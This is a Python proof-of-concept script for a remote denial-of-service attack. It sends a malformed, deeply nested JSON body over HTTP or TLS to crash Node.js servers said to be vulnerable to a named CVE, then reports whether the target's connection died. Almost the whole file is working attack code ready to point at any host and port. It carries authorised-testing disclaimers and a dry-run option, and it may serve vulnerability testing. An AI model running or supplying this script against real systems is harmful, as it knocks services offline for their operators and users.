#!/usr/bin/env python3
"""
CVE-2026-143945 — Remote DoS Trigger

Sends a malformed, deeply nested JSON body to an HTTP endpoint that parses
JSON request bodies. On a vulnerable Node.js build (26.0.0–26.15.0), the
failed parse corrupts V8 process memory.

Trigger condition: the process only crashes if the application reuses the
request body after the failed parse (for example, calls body.split(), logs /
echoes / processes the body string, or otherwise touches the corrupted value).
An endpoint that parses JSON and immediately returns an error without reusing
the body may survive even on a vulnerable build.

TLS certificate and hostname verification are enabled by default. Use
--insecure only for authorised test targets with self-signed or otherwise
untrusted certificates.

This achieves DENIAL OF SERVICE only. It does not attempt code execution.

AUTHORISED TESTING ONLY.

Usage:
  python3 remote_poc.py <host> <port> [--path /] [--depth 10000]
                        [--tls] [--insecure] [--timeout 10] [--dry-run]
"""

import argparse
import socket
import ssl
import sys
import time


def build_payload(depth: int) -> bytes:
    """'[1,\\n' repeated depth times, then '1]'. Outer '[' is never closed."""
    return (b"[1,\n" * depth) + b"1]"


def connect(host, port, tls, insecure, timeout):
    if tls:
        ctx = ssl.create_default_context()
        if insecure:
            ctx.check_hostname = False
            ctx.verify_mode = ssl.CERT_NONE
        raw = socket.create_connection((host, port), timeout=timeout)
        return ctx.wrap_socket(raw, server_hostname=host)
    return socket.create_connection((host, port), timeout=timeout)


def send(host, port, path, payload, tls, insecure, timeout):
    """Return (ok, detail). ok=False means the connection died (likely a crash)."""
    hdrs = {
        "Host": host,
        "Content-Type": "application/json",
        "Content-Length": str(len(payload)),
        "Connection": "close",
        "User-Agent": "cve-2026-143945-poc",
    }

    req = f"POST {path} HTTP/1.1\r\n".encode()
    for k, v in hdrs.items():
        req += f"{k}: {v}\r\n".encode()
    req += b"\r\n" + payload

    try:
        sock = connect(host, port, tls, insecure, timeout)
    except ssl.SSLError as e:
        hint = "" if insecure else " (use --insecure only for authorised self-signed test targets)"
        return False, f"TLS verification failed: {e}{hint}"
    except OSError as e:
        return False, f"connect failed: {e}"

    try:
        sock.settimeout(timeout)
        sock.sendall(req)
        chunks = []
        try:
            while True:
                b = sock.recv(4096)
                if not b:
                    break
                chunks.append(b)
                if sum(len(c) for c in chunks) > 8192:
                    break
        except socket.timeout:
            return True, "no response within timeout (server may be hung)"
        data = b"".join(chunks)
        if not data:
            return False, "connection closed with no response"
        line = data.split(b"\r\n", 1)[0].decode("latin-1", "replace")
        return True, f"HTTP response: {line!r}"
    except (ConnectionResetError, BrokenPipeError) as e:
        return False, f"connection reset: {e}"
    except socket.timeout:
        return False, "timed out waiting for server"
    finally:
        try:
            sock.close()
        except OSError:
            pass


def main():
    ap = argparse.ArgumentParser(
        description="CVE-2026-143945 Remote DoS Trigger",
        epilog=(
            "Note: the crash requires the target application to reuse the request "
            "body after JSON.parse() fails. Parsing alone does not establish it."
        ),
    )
    ap.add_argument("host")
    ap.add_argument("port", type=int)
    ap.add_argument("--path", default="/")
    ap.add_argument("--depth", type=int, default=10000,
                    help="nesting depth (>= ~7200 required; default 10000)")
    ap.add_argument("--tls", action="store_true",
                    help="use TLS; certificate and hostname verification enabled by default")
    ap.add_argument("--insecure", action="store_true",
                    help="disable TLS certificate verification (authorised self-signed targets only)")
    ap.add_argument("--timeout", type=float, default=10.0)
    ap.add_argument("--dry-run", action="store_true")
    args = ap.parse_args()

    payload = build_payload(args.depth)
    scheme = "https" if args.tls else "http"
    print(f"[*] target  {scheme}://{args.host}:{args.port}{args.path}")
    print(f"[*] payload {len(payload)} bytes, depth {args.depth}")

    if args.tls and args.insecure:
        print("[!] TLS certificate verification DISABLED (--insecure)")

    if args.dry_run:
        print("[*] dry-run: nothing sent")
        return 0

    t0 = time.time()
    ok, detail = send(args.host, args.port, args.path, payload,
                      args.tls, args.insecure, args.timeout)
    dt = time.time() - t0
    print(f"[*] request completed in {dt:.2f}s")

    if ok:
        print(f"[+] target RESPONDED  ({detail})")
        print("    -> no crash from this request. The endpoint may not reuse the")
        print("       parsed body after the failed parse, may run a patched build,")
        print("       or a proxy may absorb it.")
        return 0

    print(f"[!] target connection FAILED: {detail}")
    print("    -> consistent with a crash (DoS). Verify the process is gone / restarts.")
    return 1


if __name__ == "__main__":
    sys.exit(main())
